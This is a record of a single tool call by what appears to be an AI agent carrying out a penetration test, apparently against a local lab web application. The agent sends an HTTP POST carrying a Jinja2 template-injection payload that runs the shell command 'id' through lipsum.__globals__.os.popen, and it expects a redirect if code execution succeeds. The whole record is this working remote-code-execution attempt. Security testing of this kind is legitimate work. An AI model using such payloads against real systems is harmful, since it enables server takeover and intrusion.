# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示lipsum.__globals__可访问且os.popen('id')成功执行无异常，500表示该gadget不可用或语法错误","directly_call_identifier":"test_lipsum_safe_rce_baseline","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if lipsum.__globals__.os.popen('id').read() %}{{7*7}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"next_movements":[{"id":"establish_negative_baseline","op":"doing"}]}
```

